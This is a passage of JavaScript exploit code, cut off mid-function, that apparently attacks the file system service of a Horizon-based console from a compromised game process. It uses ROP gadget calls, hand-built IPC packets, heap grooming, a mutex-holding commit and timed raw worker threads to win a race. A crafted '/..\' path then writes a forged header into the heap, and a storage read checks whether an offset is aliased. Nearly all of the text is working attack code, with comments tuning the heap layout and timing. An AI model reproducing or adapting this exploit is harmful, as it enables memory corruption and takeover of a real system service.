 * forms charge 0x640 for one rename when measured inline, so the dose does not depend on it.
 */
function buildGuardPacket(packet, source, destination) {
    prepPacket(packet, (4 | (2 << 16)) >>> 0, 8, [[32, CMIF_MAGIC], [40, RENAME_CMD]]);
    writeXDesc(packet, 8, source, PATH_BYTES);
    writeXDesc(packet, 16, destination, PATH_BYTES, 1);
    applyCmifContext(packet, 9);
}

/*
 * The memory report, sent on a direct session: no CMIF context token, unlike the fork, whose
 * accounting request travels on its domain root. Sending it on the save clone answers 0x7 and
 * leaves the trigger's own send broken.
 */
function buildCounterPacket(packet) {
    prepPacket(packet, 4, 8, [[16, CMIF_MAGIC], [24, MEMORY_REPORT_CMD]]);
}

/*
 * The trigger: GetEntryType with one 0x351 path, the request whose copy lands in the fifth
 * chunk of P when the four guard chunks are still live. Same flat form and context as the
 * guards, because it is sent from a raw worker too.
 */
function buildTriggerPacket(packet, source, length) {
    prepPacket(packet, (4 | (1 << 16)) >>> 0, 8, [[16, CMIF_MAGIC], [24, GETENTRY_CMD]]);
    writeXDesc(packet, 8, source, length);
    applyCmifContext(packet, 9);
}

/*
 * The descriptor's first word carries the size in its upper half. The seven requests share one
 * packet and one buffer, so only this word is rewritten between sends, from the wave thread.
 */
function triggerLengthWord(source, length) {
    const addr3235 = Number((source >> 32n) & 0xFn);
    const addr3638 = Number((source >> 36n) & 0x7n);

    return BigInt(((length << 16) | (addr3638 << 6) | (addr3235 << 12)) >>> 0);
}

/*
 * The copy plan, taken from the production wave: nulWrites splits the header into one request
 * per zero byte, longest first, and configurePayload puts the filler, the `/..\` prefix, the
 * step bytes at the marker and the NUL that terminates the copy right after them. Each request
 * therefore copies exactly up to its own NUL, which is what writes the zero.
 */
function buildTriggerWrites(packet, source) {
    const steps = [];

    for (const step of nulWrites(TRIGGER_ALIAS_PREFIX)) {
        const terminator = TRIGGER_AIM + step.bytes.length;

        steps.push({fn: F_SignalToAddress,
            args: [source + BigInt(terminator), 0n, 1n, 0n]});
        steps.push({fn: F_SignalToAddress,
            args: [packet + 8n, triggerLengthWord(source, terminator + 1), 0n, 0x7FFFFFFFn]});
        steps.push(waveSend(packet));
    }

    return steps;
}

/*
 * IFile::Write of one byte through a map alias, the shape ipcWriteFileChecked uses and the one
 * the fork dirties its commit blocks with. A write option of zero leaves the block dirty
 * without forcing a flush, which is what makes the later commit hold the mutex.
 */
function buildWritePacket(packet, source, offset, size) {
    const addrLow = Number(source & 0xFFFFFFFFn);
    const bWord2 = 1 |
        (Number((source >> 36n) & 0x7n) << 2) |
        (Number((BigInt(size) >> 32n) & 0xFn) << 24) |
        (Number((source >> 32n) & 0xFn) << 28);

    prepPacket(packet, (4 | (1 << 20)) >>> 0, 0x0E, []);
    write32(packet + 0x08n, BigInt(size));
    write32(packet + 0x0Cn, BigInt(addrLow >>> 0));
    write32(packet + 0x10n, BigInt(bWord2 >>> 0));
    write32(packet + 0x20n, 0x49434653n);
    write32(packet + 0x28n, 1n);
    write32(packet + 0x30n, 0n);
    write64(packet + 0x38n, BigInt(offset));
    write64(packet + 0x40n, BigInt(size));
}

function buildCommitPacket(packet) {
    prepPacket(packet, 4, 8, [[16, CMIF_MAGIC], [24, COMMIT_CMD]]);
    /*
     * Token 9, the value the guards and the trigger already use on a clone of this mount. The
     * production stamps 3 on its commit role, which did not answer here: `cmd 10` came back as
     * a malformed reply in 200 us and the save mutex was never held.
     */
    applyCmifContext(packet, 9);
}

/*
 * Build a worker frame once. `sendIndexes` lists the steps that carry a session handle, so
 * the handle slots are known before the frame is launched: a sent worker mutates its own
 * frame, and the pristine copy is what a second launch restores from.
 */
function makeWaveWorker(steps, sendIndexes, scheduling) {
    const built = buildRawFrame(steps);

    const worker = {
        frame: built.frame,
        size: built.size,
        count: built.count,
        scheduling: scheduling,
        backup: allocPage(built.size),
        stack: allocPage(RAW_THREAD_STACK_SIZE),
        handleBuf: allocPage(0x10),
        handleSlots: sendIndexes.map(index =>
            frameArgSlot(built.frame, built.count, index, 0))
    };

    call_rop(GADGET_MEMCPY, worker.backup, worker.frame, BigInt(built.size));

    return worker;
}

/*
 * Pin every worker to the borrowed core. Horizon runs the lowest numeric priority first, so
 * one step per role makes guard0 outrank guard1, which outranks the trigger, the way the
 * production wave orders its slots. `WAVE_ORDERED_PRIORITIES` decides whether that ordering is
 * applied: it is off because it measured worse for the dose, not because it is wrong.
 */
function waveScheduling(base, index) {
    return {priority: base.priority + index * WAVE_PRIORITY_STEP, core: base.core};
}

function launchWaveWorker(worker, handle) {
    call_rop(GADGET_MEMCPY, worker.frame, worker.backup, BigInt(worker.size));

    /*
     * A worker can send on more than one session: the trigger reads the counter on the direct
     * session and fires on the save clone. Pass one handle for every send, or one per send.
     */
    worker.handleSlots.forEach((slot, index) => {
        const target = Array.isArray(handle) ? handle[index] : handle;

        write64(slot, BigInt(target));
    });

    const raw = createRawWorker(worker.frame, worker.scheduling,
                                {stack: worker.stack, handleBuf: worker.handleBuf});

    startRawWorker(raw);

    return raw;
}

/*
 * Everything the wave needs. The frames, stacks and packets are payload-side pages, so the FS
 * heap never sees them; the two session clones are not free there, each costs 0x1c0, which is
 * why they are taken before the pipeline shapes anything rather than inside the window.
 */
function preparePlacementWave(readerSession) {
    const mount = getMountHandle("save");

    if (!mount) {
        return failure("mount", "the save mount is unavailable");
    }

    const scheduling = borrowThreadScheduling();

    if (!scheduling) {
        return failure("scheduling", "could not borrow raw thread scheduling");
    }

    /* Same bound as the production wave: every role needs a priority above 63 to sit on. */
    const lastPriority = scheduling.priority + WAVE_PRIORITY_STEP;

    if (lastPriority > 63) {
        return failure("priority", "base=" + scheduling.priority + "; need=" + lastPriority);
    }

    const signal = allocPage(0x1000);

    call_rop(GADGET_MEMSET, signal, 0n, 0x1000n);

    const guards = [];

    for (let index = 0; index < WAVE_GUARDS; index++) {
        /* One stands in for a handle the wave clones just before it launches the guard. */
        const handle = index < GUARDS_CLONED_EARLY
            ? cloneObject(mount.handle, mount.objId) : 1;
        const source = allocPage(PATH_BYTES + 0x100);
        const destination = allocPage(PATH_BYTES + 0x100);
        const packet = allocPage(0x2000);
        const path = normalizedPath(WAVE_DIR + "/absent" + index, PATH_CHARS);

        if (!handle || !source || !destination || !packet) {
            if (handle) {
                closeHandle(handle);
            }

            guards.forEach(guard => closeHandle(guard.handle));
            return failure("setup", "guard " + index + " could not be allocated");
        }

        writeStr(source, path);
        writeStr(destination, path.slice(0, -1) + "x");
        buildGuardPacket(packet, source, destination);

        const started = signal + BigInt(START_GUARD_BASE + index * 8);
        const done = signal + BigInt(DONE_GUARD_BASE + index * 8);
        const worker = makeWaveWorker([
            waveWait(signal + BigInt(GATE_GROUP_RELEASED)),
            waveSleep(GUARD_DELAYS_NS[index]),
            waveMarkDone(started),
            waveMarkDone(signal + BigInt(GATE_GUARD_LAUNCHED_BASE + index * 8)),
            waveSend(packet),
            waveMarkDone(done)
        ], [4], waveScheduling(scheduling, GUARD_PRIORITY_BASE + index));

        guards.push({index, handle, source, destination, packet, started, done, worker});
    }

    /*
     * The readback needs a storage handle, not a domain object id: the step 6 targets live in
     * the arena's domain table, and ipcStorageRead sends on a session. This one costs 0x1B30
     * in the FS heap, so it is opened before the pipeline shapes anything.
     */
    const candidate = openContentStorage(readerSession);

    if (!candidate) {
        guards.forEach(guard => closeHandle(guard.handle));
        return failure("setup", "the readback storage could not be opened");
    }

    /*
     * The commit's own session, scratch directory and dirty file. The dirty blocks are written
     * here, before the shaping, so their block cache is part of the heap the pipeline builds
     * on; the commit inside the wave is what flushes them and holds the save mutex.
     */
    const commitHandle = RUN_COMMIT ? cloneObject(mount.handle, mount.objId) : 0;
    const commitPacket = RUN_COMMIT ? allocPage(0x2000) : 0;
    /*
     * The whole dirty file in one buffer, as production allocates it: DIRTY_FILE_SIZE plus one
     * page of margin, filled with 0x66.
     */
    const commitSource = RUN_COMMIT ? allocPage(COMMIT_FILE_BYTES + 0x2000) : 0;
    let commit = null;

    if (RUN_COMMIT && commitSource) {
        call_rop(GADGET_MEMSET, commitSource, 0x66n, BigInt(COMMIT_FILE_BYTES));
    }

    if (RUN_COMMIT && !commitSource) {
        guards.forEach(guard => closeHandle(guard.handle));
        return failure("dirty", "no payload buffer for the 7 MiB dirty write");
    }

    if (RUN_COMMIT && !commitHandle) {
        guards.forEach(guard => closeHandle(guard.handle));
        return failure("setup", "the commit session could not be cloned");
    }

    let created = 0;
    let armCommit = -1;
    let armCommitMs = -1;
    let load = null;
    let charge = null;
    let chargeFile = 0;

    if (RUN_COMMIT) {
        ipcDeleteDirectoryRecursively(commitHandle, WAVE_DIR);
        const armStarted = Date.now();
        armCommit = ipcCommit(commitHandle);
        armCommitMs = Date.now() - armStarted;
        ipcCreateDirectory(commitHandle, WAVE_DIR);
        created = ipcCreateFile(commitHandle, COMMIT_PATH, COMMIT_FILE_BYTES);

        /*
         * A previous run leaves its commit file behind, and this one then never arms: the run
         * grooms the whole heap and skips the wave. Remove the stale file and try once more,
         * which is what makes two runs in a row possible without a reboot.
         */
        if (created !== 0) {
            const stale = created;

            const removal = ipcDeleteFileChecked(commitHandle, COMMIT_PATH);
            created = ipcCreateFile(commitHandle, COMMIT_PATH, COMMIT_FILE_BYTES);
            note("dirty: create answered " + hex(stale) + ", delete answered " +
                hex(removal.result) + ", retried create = " + hex(created));
        }

    }

    /*
     * Files whose open will be used to fill the path scratch slab inside the wave. Creating
     * them belongs here, in the ordinary phase, because creating is itself a path operation
     * and would allocate a scratch of its own at the wrong moment.
     */
    /*
     * Fillers for the path scratch slab. Opening a file runs the same 0x301 normaliser a rename
     * does, so these six opens occupy the chunks still free in the existing class-42 slab.
     * Without them the two guard renames take four chunks inside that old slab, the trigger's
     * scratch lands at the ninth chunk of it, and an aim of 0x340 writes into unrelated heap.
     * With them the renames have to carve a fresh page, and the trigger's scratch becomes its
     * fifth chunk -- the only configuration where 0x1000 - 4 * 0x330 can reach a target array.
     */
    const waveFillPaths = [];

    for (let index = 0; index < SCRATCH_FILL; index++) {
        const path = WAVE_DIR + "/fill" + index;

        if (ipcCreateFile(commitHandle, path, 0x10) === 0) {
            waveFillPaths.push(path);
        }
    }

    if (RUN_COMMIT && created !== 0) {
        guards.forEach(guard => closeHandle(guard.handle));
        closeHandle(commitHandle);
        return failure("dirty", "the commit file could not be created (" + hex(created) + ")");
    }

    /*
     * The pad's packet, in the shape ipcCreateFile builds, with the CMIF context a raw worker
     * needs. The file it creates goes away with the wave directory.
     */
    let pad = null;
    let padPacket = 0;
    let padSource = 0;

    if (RUN_COMMIT) {
        padSource = allocPage(PATH_BYTES + 0x100);
        padPacket = allocPage(0x2000);

        if (padSource && padPacket) {
            const padPath = normalizedPath(WAVE_DIR + "/pad", PATH_CHARS);

            writeStr(padSource, padPath);
            prepPacket(padPacket, (4 | (1 << 16)) >>> 0, 0x0c, []);
            writeXDesc(padPacket, 8, padSource, padPath.length + 1);
            write32(padPacket + 0x10n, CMIF_MAGIC);
            write32(padPacket + 0x18n, 0n);
            write32(padPacket + 0x20n, 0n);
            write32(padPacket + 0x24n, 0n);
            write64(padPacket + 0x28n, 0x10n);
            applyCmifContext(padPacket, 9);

            pad = makeWaveWorker([
                waveWait(signal + BigInt(GATE_PAD_RELEASE)),
                waveMarkDone(signal + BigInt(START_PAD)),
                waveSend(padPacket),
                waveMarkDone(signal + BigInt(DONE_PAD))
            ], [PAD_SEND_STEP], waveScheduling(scheduling, 0));
        }
    }

    if (RUN_COMMIT) {
        buildCommitPacket(commitPacket);

        commit = makeWaveWorker([
            waveWait(signal + BigInt(GATE_COMMIT_RELEASE)),
            waveMarkDone(signal + BigInt(START_COMMIT)),
            {fn: F_SignalToAddress, args: [signal + BigInt(GATE_COMMIT_LAUNCHED), 1n, 0n, 0x7FFFFFFFn]},
            waveTick(),
            waveSend(commitPacket),
            waveTick(),
            waveMarkDone(signal + BigInt(DONE_COMMIT))
        ], [COMMIT_SEND_STEP], waveScheduling(scheduling, 0));
    }

    /*
     * The charge: the 7 MiB write, sent from a raw worker so it is still in flight when the
     * guards queue. The file handle is opened here and stays open until the wave is over; the
     * worker only carries the packet.
     */
    let chargePacket = 0;

    if (RUN_COMMIT && created === 0) {
        chargeFile = ipcOpenFile(commitHandle, COMMIT_PATH, 3);
        chargePacket = allocPage(0x2000);

        if (chargeFile && chargePacket) {
            buildWritePacket(chargePacket, commitSource, 0, COMMIT_FILE_BYTES);

            charge = makeWaveWorker([
                waveWait(signal + BigInt(GATE_CHARGE_RELEASE)),
                waveMarkDone(signal + BigInt(START_CHARGE)),
                {fn: F_SignalToAddress, args: [signal + BigInt(GATE_CHARGE_LAUNCHED), 1n, 0n, 0x7FFFFFFFn]},
                waveTick(),
                waveSend(chargePacket),
                waveTick(),
                waveMarkDone(signal + BigInt(DONE_CHARGE))
            ], [CHARGE_SEND_STEP], waveScheduling(scheduling, 0));
        }
    }

    /*
     * Production's W1. A 64 KiB IStorage::Read on the content storage, sent from a raw worker
     * while the commit takes the save mutex: this is the load the guards queue behind in the
     * production wave (src/core/steps/setup.mjs builds REQ[1] the same way). The read itself
     * also has to be in flight when the guards arrive, so its duration is measured with the
     * same two ticks the commit carries.
     */
    let loadPacket = 0;

    if (RUN_COMMIT && candidate) {
        loadPacket = allocPage(0x2000);
        prepareIpcStorageReadPacket(loadPacket, 0, LOAD_READ_BYTES, allocPage(LOAD_READ_BYTES));

        load = makeWaveWorker([
            waveWait(signal + BigInt(GATE_LOAD_RELEASE)),
            waveMarkDone(signal + BigInt(START_LOAD)),
            {fn: F_SignalToAddress, args: [signal + BigInt(GATE_LOAD_LAUNCHED), 1n, 0n, 0x7FFFFFFFn]},
            waveTick(),
            waveSend(loadPacket),
            waveTick(),
            waveMarkDone(signal + BigInt(DONE_LOAD))
        ], [LOAD_SEND_STEP], waveScheduling(scheduling, 0));
    }

    const triggerPacket = allocPage(0x2000);
    const triggerSource = allocPage(TRIGGER_PATH_BYTES + 0x100);
    const triggerHandle = cloneObject(mount.handle, mount.objId);

    if (!triggerHandle) {
        guards.forEach(guard => closeHandle(guard.handle));
        return failure("setup", "the trigger session could not be cloned");
    }

    /*
     * Same shape as the fork: the `..\` prefix picks the normaliser branch that copies the
     * path, the body is filler, and the forged header is written at `TRIGGER_AIM` inside the
     * buffer. For now the tail is a recognisable marker, because the header content is the
     * last thing the port needs and the readback tells whether it landed.
     */
    /*
     * Same bytes configurePayload writes: 0x42 filler, the `/..\` prefix that selects the
     * copying branch, and the header at the marker with a zero standing in as 0x42.
     */
    writeStr(triggerSource, "/..\\" + "B".repeat(TRIGGER_PATH_BYTES - 6));

    for (let index = 0; index < TRIGGER_ALIAS_PREFIX.length; index++) {
        const byte = TRIGGER_ALIAS_PREFIX[index] || 0x42;

        write8(triggerSource + BigInt(TRIGGER_AIM + index), BigInt(byte));
    }

    buildTriggerPacket(triggerPacket, triggerSource, TRIGGER_PATH_BYTES - 1);

    /*
     * The shot comes first and the counter reads follow it. Reading before the shot put a full
     * payload round trip inside the window: once parked requests saturate the service's
     * handler pool, cmd 1009 waits for a free thread and the reads took 3.6 ms instead of 0.4,
     * which left the guards finished before the trigger allocated. Nothing needs those numbers
     * to decide anything: the readback is the verdict.
     */
    const accounting = [allocPage(0x2000), allocPage(0x2000)];

    accounting.forEach(buffer => buildCounterPacket(buffer));

    /*
     * One extra request in the ordinary phase records where the free counter sits in the reply.
     * Nothing gates on it any more, and the sample stays because the ordinary phase has been
     * measured to the byte with it in place.
     */
    const layoutPacket = allocPage(0x2000);

    buildCounterPacket(layoutPacket);

    const layout = sampleFree(readerSession, layoutPacket);
    const freeOffset = layout.ok ? layout.start + FREE_COUNTER_INDEX * 8 : 0;

    const triggerSteps = [
        waveWait(signal + BigInt(GATE_GROUP_RELEASED)),
        waveWait(signal + BigInt(FIRE_GATE)),
        waveMarkDone(signal + BigInt(START_TRIGGER))
    ];

    triggerSteps.push(...buildTriggerWrites(triggerPacket, triggerSource));

    /*
     * The guard completion bytes, copied the instant the copy has left: a byte still zero there
     * means that rename was still in the service when the trigger allocated, so its two path
     * chunks were live. The counter alone cannot say how many holders were real.
     */
    const parkedBuf = triggerSource + BigInt(TRIGGER_PATH_BYTES + 0x40);

    for (let index = 0; index < WAVE_GUARDS; index++) {
        triggerSteps.push({fn: GADGET_MEMCPY,
            args: [parkedBuf + BigInt(index),
                signal + BigInt(DONE_GUARD_BASE + index * 8), 1n, 0n]});
    }

    /*
     * Two reads after the shot, sampled while the charge still holds the mount: they show the
     * guards' chunks and whatever the trigger's own copy took.
     */
    triggerSteps.push(waveSend(accounting[0]));
    triggerSteps.push(waveSend(accounting[1]));
    triggerSteps.push(waveMarkDone(signal + BigInt(DONE_TRIGGER)));

    /*
     * Every send needs its own handle slot. A send whose slot stays zero asks the kernel to
     * send on handle zero and fails at the transport, which is silent in the log: the packet
     * keeps the previous reply. The header install is seven requests, one per zero byte, so a
     * single slot would have written one of them and left the forged header incomplete. The
     * two accounting reads use the direct session, the seven header writes use the save clone.
     */
    const triggerSends = triggerSteps
        .map((step, index) => (step.fn === IPC_SEND_DISPATCHER ? index : -1))
        .filter(index => index >= 0);
    const triggerHandles = triggerSends.map(() => triggerHandle);

    /* The last two sends are the counter reads, and they go on the direct session. */
    triggerHandles[triggerHandles.length - 2] = readerSession;
    triggerHandles[triggerHandles.length - 1] = readerSession;

    const trigger = makeWaveWorker(triggerSteps, triggerSends,
                                   waveScheduling(scheduling, TRIGGER_PRIORITY));

    return {ok: true, signal, guards, commit, commitHandle, commitPacket, mountObjId: mount.objId,
        load, loadPacket, charge, chargePacket, chargeFile, pad, padPacket,
        mountHandle: mount.handle,
        trigger, triggerHandle, triggerPacket, accounting, dirtyWrites: 0,
        candidate, scheduling, triggerSource,
        triggerHandles, commitSource, waveFillPaths, armCommit, armCommitMs, parkedBuf,
        fillPacket: allocPage(0x2000), fillPath: allocPage(0x1000),
        readbackHandles: [candidate],
        gate: freeOffset > 0, freeOffset,
        readbackBufs: [allocPage(0x100), allocPage(0x100)],
        waitBuf: allocPage(0x20)};
}

/*
 * How many guard handlers were still in flight when the reader sampled. A completion byte is
 * set after its send returns, so an unset byte means the request is still parked in the
 * server, which is the state the dose needs.
 */

/* Poll a worker's flag from the payload thread, synchronously: the game loop stays out. */
function waitForWaveGate(address) {
    for (let slice = 0; slice < WAVE_SLICES; slice++) {
        if (Number(read8(address)) & 0xff) {
            return slice + 1;
        }

        call_rop(F_Sleep, WAVE_SLICE_NS);
    }

    return 0;
}


/*
 * The gate the fork checks before it fires: a dip of two guards means both handlers were in
 * the window together, one guard means they serialised and the page is not framed the way the
 * shot needs. `open-late` is the same dip read after the first handler returned: the low-water
 * still proves the overlap, only the live witness is gone. `carve-only` is a window that paid
 * for a whole class-42 page instead of chunks, so the dose itself is not in the reading.
 */


/*
 * The verdict the worker acts on. Both accounting samples must land inside a band around the
 * four-chunk charge, because the request itself leaves between 0x70 and 0xD0 behind and that
 * transient moves between the two reads. The band stops well short of a three-chunk dose
 * (0x990) and of a page carve, so a wrong window still rejects.
 */
/* Whether the trigger reached its send, and whether it came back. */
function triggerTelemetry(prepared) {
    const started = Number(read8(prepared.signal + BigInt(START_TRIGGER))) & 0xff;
    const done = Number(read8(prepared.signal + BigInt(DONE_TRIGGER))) & 0xff;

    return "started=" + started + " done=" + done;
}

function describeWaveReply(packet) {
    const reply = cmifReply(packet);

    return hex(Number(reply.result) >>> 0);
}

/*
 * How long a worker's send held, as raw ticks and microseconds, read back from the two
 * samples in its frame. A step that never ran still holds the sentinel: "never".
 */
function frameHold(worker, beforeIndex, afterIndex) {
    const before = readFrameResult(worker.frame, beforeIndex);
    const after = readFrameResult(worker.frame, afterIndex);

    if (!(before > 0n) || !(after > before)) {
        return "never";
    }

    const ticks = after - before;

    return ticks.toString() + "t/" + Math.round(ticksToUs(ticks)) + "us";
}

/*
 * The first four words of a packet. Read after a wave, they are either a reply header or
 * whatever the server left behind, which is the difference between a rejected request and one
 * that never reached an object.
 */
function packetHead(packet) {
    return [0, 4, 8, 12]
        .map(offset => hex(Number(read32(packet + BigInt(offset))) >>> 0))
        .join(",");
}

/*
 * 16 bytes read through an opened storage, as hex. A read allocates one 0x4000 block in the FS
 * heap and frees it, so both offsets are read together and the wave's baseline is taken after
 * them: the transient must not sit in the window the guards are measured in.
 */
function readStorageHex(handle, offset, buffer) {
    const read = ipcStorageRead(handle, offset, READBACK_BYTES, buffer);

    if (read.error !== 0) {
        return null;
    }

    let text = "";

    for (let index = 0; index < READBACK_BYTES; index++) {
        text += (Number(read8(buffer + BigInt(index))) & 0xff).toString(16).padStart(2, "0");
    }

    return text;
}

function measureReadback(handle, buffers) {
    return {
        control: readStorageHex(handle, 0, buffers[0]),
        alias: readStorageHex(handle, ALIAS_OFFSET, buffers[1])
    };
}

/*
 * The alias signature: the forged entry makes offset 0x1400000 resolve to the first data
 * block, so the alias read comes back equal to the offset-0 read while it differed before.
 * `original` means the read is unchanged, which is what a short dose produces.
 */
function classifyReadback(before, after) {
    if (!before || !after || !before.control || !after.control) {
        return "unreadable";
    }

    if (after.alias === after.control && before.alias !== before.control) {
        return "aliased";
    }

    if (after.alias === before.alias) {
        return "original";
    }

    return "changed";
}

/*
 * Release P and only P, then run the wave on the hole it leaves. The block is the whole slab
 * of the page the aim is built on -- the 127 children and the permanent -- so closing it makes
 * P the one page a bottom-first carve can take. The fine burst and the parking pages stay
 * open until cleanup: their pages sit below the frontier, and freeing them here would hand the
 * path class lower pages to carve instead of P. The return is deferred to a page-demanding
 * allocation, so the counter is read before, after the yields that let the game's own traffic
 * apply the free, and after the kick.
 */
async function runPlacementWave({readerSession, packet, arena, block, prepared}) {
    /*
     * The readback baseline comes first, then a sample that absorbs the read's transient, so
     * `before` is taken on a quiet heap.
     */
    /*
     * Every storage is read, not just the one opened at arming: the block the forged way lands
     * on belongs to whichever storage was carved where the tail points, and reading a single
     * handle turns a hit on any other one into a miss.
     */
    const readbackHandles = prepared ? prepared.readbackHandles || [] : [];
    const readbackBefore = readbackHandles.length > 0
        ? readbackHandles.map(handle => measureReadback(handle, prepared.readbackBufs)) : null;

    if (readbackBefore) {
        sampleFree(readerSession, packet);
    }

    note("7 readback: storages=" + readbackHandles.length +
        " first=" + (readbackBefore ? readbackBefore[0].control : "?") +
        " alias=" + (readbackBefore ? readbackBefore[0].alias : "?"));

    const before = sampleFree(readerSession, packet);


    /*
     * Fill the path scratch slab before the release. Opening a file runs the same 0x301
     * normaliser a rename does, so these six opens take the chunks still free in the existing
     * class-42 slab; the two guard renames then have to carve, and the trigger's scratch
     * becomes the fifth chunk of a page. With the fill after the kick the run died there, so
     * it keeps the order that already produced the page-plus-four-chunks dose once.
     */
    const beforeRelease = sampleFree(readerSession, packet);

    /*
     * P's slab only, permanent included: the one page the wave is built to frame. The parking
     * pages and the fine burst are not closed here -- they go back at cleanup -- because their
     * pages sit below the frontier, and the full close was measured handing the pool about
     * 0xcb20 (close=0x4c60 kick=0x7fe0, 2026-12-07): thirteen pages, of which any could steal
     * the carve P needs to take.
     *
     * The old "closing the block alone returns nothing" reading was deferred, not absent: a
     * page comes back on the next page-demanding allocation, and the kick of that era served
     * its chunk from the class-2 freelist the 6a release had left, so it never asked for a
     * page. The waits below are what apply the return, through the game's own traffic.
     */
    const closeFailures = closeChildren(arena.session, block, packet);

    /*
     * Let the close land. A thread sleep does not do it -- the free is applied when the game's
     * own file system traffic resumes -- so this yields instead, then repeats the same wait
     * with nothing closed to measure what the game churn does on its own.
     */
    await waitMs(RELEASE_SETTLE_MS);

    const releaseControl = sampleFree(readerSession, packet);

    await waitMs(RELEASE_CONTROL_MS);
    const released = sampleFree(readerSession, packet);
    const kick = openBurst(arena, packet, 1);
    const base = sampleFree(readerSession, packet);

    /*
     * The kick takes the page the block released, and has to give it back: the allocator only
     * returns a page once it is asked for and empty, so closing the 128 chunks alone changes
     * nothing. Left open, the kick keeps that page as a class-2 object and the guards' rename
     * scratch carves somewhere else entirely -- which is exactly what the dose showed, 0xCC0
     * at every run whatever the geometry. Closed here, the page is free again when the first
     * rename asks for its 0x301 scratch, and the scratch slab is the thing that takes it.
     */
    if (kick.ok && kick.objects.length > 0) {
        closeChildren(kick.session, kick.objects, packet);
    }


    if (!before.ok || !beforeRelease.ok || !released.ok || !base.ok) {
        const failed = [before, beforeRelease, released, base].find(sample => !sample.ok);

        note("7 wave: counter read failed (" + failed.stage + ": " + failed.detail + ")");
        return {kick, last: base};
    }

    const closeBytes = beforeRelease.ok && released.ok
        ? released.free - beforeRelease.free : 0;

    const kickBytes = base.free - released.free;
    const kickLabel = kick.ok ? kick.objects.length : 0;

    if (!prepared) {
        note("5d page release: close=" + signedHex(closeBytes) +
            " kick=" + signedHex(kickBytes) + " chunks=" + block.length +
            " closes=" + closeFailures + "/" + block.length + " (wave skipped)");

        return {kick, last: base};
    }

    const guards = prepared.guards;
    /*
     * Every guard, however many the wave was armed with. Hard-coding two of them created the
     * remaining workers and never launched or joined them, which is not something the join loop
     * can recover from.
     */
    /*
     * The two guards that were not cloned at arm time take their clone here. What those clones
     * cost is sampled around them: they are the only allocation this probe makes between the
     * construction and the window, and a carved page here would move the slab the guards are
     * meant to find.
     */
    const beforeClones = sampleFree(readerSession, packet);

    for (const guard of prepared.guards) {
        if (guard.handle === 1) {
            guard.handle = cloneObject(prepared.mountHandle, prepared.mountObjId);
        }
    }

    const afterClones = sampleFree(readerSession, packet);
    const cloneCost = beforeClones.ok && afterClones.ok
        ? afterClones.free - beforeClones.free : 0;

    const waveGuards = prepared.guards.filter(guard => guard.handle !== 0);

    /* Filled by the fire poll below and printed on the gate line after the wave. */
    let fireLaunched = 0;
    let fireAttempts = 0;

    const padHandle = prepared.pad
        ? cloneObject(prepared.mountHandle, prepared.mountObjId) : 0;

    prepared.padHandle = padHandle;
    const launched = [
        prepared.charge ? launchWaveWorker(prepared.charge, prepared.chargeFile) : null,
        prepared.commit ? launchWaveWorker(prepared.commit, prepared.commitHandle) : null,
        prepared.load ? launchWaveWorker(prepared.load, prepared.candidate) : null,
        prepared.pad && padHandle
            ? launchWaveWorker(prepared.pad, padHandle) : null,
        ...waveGuards.map(guard => launchWaveWorker(guard.worker, guard.handle)),
        launchWaveWorker(prepared.trigger, prepared.triggerHandles)
    ];

    note("7 wave: guards=" + waveGuards.length +
        " after-fill=" + hex(beforeRelease.ok ? beforeRelease.free : 0) +
        " wait=" + hex(releaseControl.ok ? releaseControl.free : 0) +
        " churn=" + signedHex(beforeRelease.ok && releaseControl.ok
        ? releaseControl.free - beforeRelease.free : 0) +
        " base=" + hex(base.free) + " release=" + signedHex(closeBytes) +
        " kick=" + signedHex(kickBytes) + " clones=" + signedHex(cloneCost) +
        " launching=" + launched.length);

    const active = launched.filter(worker => worker !== null);

    /* Let every worker reach its gate before the signal, as the production wave does. */
    call_rop(F_Sleep, WAVE_SETTLE_NS);
    let commitLaunched = 0;

    if (prepared.commit) {
        note("7 stage: settle done, dirtying the file");

        /*
         * The charge goes in flight first and the payload waits for it to be sent, so the
         * guards are released behind a request that is already being served. Then the commit
         * and the read, then the release lead.
         */
        if (prepared.charge) {
            call_rop(F_SignalToAddress, prepared.signal + BigInt(GATE_CHARGE_RELEASE), 1n, 0n, 0x7FFFFFFFn);
            call_rop(F_WaitForAddress, prepared.signal + BigInt(GATE_CHARGE_LAUNCHED), 0n, 1n,
                     5000000000n);
        }

        call_rop(F_SignalToAddress, prepared.signal + BigInt(GATE_COMMIT_RELEASE), 1n, 0n, 0x7FFFFFFFn);
        call_rop(F_SignalToAddress, prepared.signal + BigInt(GATE_LOAD_RELEASE), 1n, 0n, 0x7FFFFFFFn);
        call_rop(F_WaitForAddress, prepared.signal + BigInt(GATE_LOAD_LAUNCHED), 0n, 1n, 5000000000n);

        commitLaunched = waitForWaveGate(prepared.signal + BigInt(GATE_COMMIT_LAUNCHED));
        /*
         * No log here. The guards must be released a lead after the commit goes in flight, and
         * a log yields to the game loop for milliseconds: logged, the release landed after a
         * 14 ms commit had already returned, and the guards serialised.
         */
    }

    /*
     * The fork's order: the commit and the read are in flight, then a release lead, then the
     * guards. Production keeps both of those busy while the renames arrive, so they park with
     * their path buffers allocated and the dose stops being an arrival race. Their measured
     * durations are in the log; if neither reaches the lead, the guards cannot park.
     */
    call_rop(F_Sleep, RELEASE_LEAD_NS);


    call_rop(F_SignalToAddress, prepared.signal + BigInt(GATE_GROUP_RELEASED), 1n, 0n, 0x7FFFFFFFn);

    /*
     * The pad goes first, one lead before the renames, so its single chunk is taken from the
     * inherited slab before they ask for theirs.
     */
    if (prepared.pad && padHandle) {
        call_rop(F_SignalToAddress, prepared.signal + BigInt(GATE_PAD_RELEASE), 1n, 0n, 0x7FFFFFFFn);
        call_rop(F_Sleep, PAD_LEAD_NS);
    }

    /*
     * Fire the instant every rename has been handed to the service. The four bytes are payload
     * memory, so this loop costs the file system nothing; FIRE_POLL_NS bounds how late the copy
     * can leave after the fourth send.
     */
    for (; fireAttempts < FIRE_POLL_SLICES; fireAttempts++) {
        fireLaunched = 0;

        for (let index = 0; index < WAVE_GUARDS; index++) {
            if (Number(read8(prepared.signal + BigInt(GATE_GUARD_LAUNCHED_BASE + index * 8))) & 0xff) {
                fireLaunched++;
            }
        }

        if (fireLaunched === WAVE_GUARDS) {
            break;
        }

        call_rop(F_Sleep, FIRE_POLL_NS);
    }

    call_rop(F_SignalToAddress, prepared.signal + BigInt(FIRE_GATE), 1n, 0n, 0x7FFFFFFFn);

    const waited = waitForWaveGate(prepared.signal + BigInt(DONE_TRIGGER));
    /*
     * The commit's tail, in payload slices of 200 us: measured from here it is the part of the
     * hold that outlived the shot, which is the number that says whether the lead sits inside
     * the window or past it.
     */
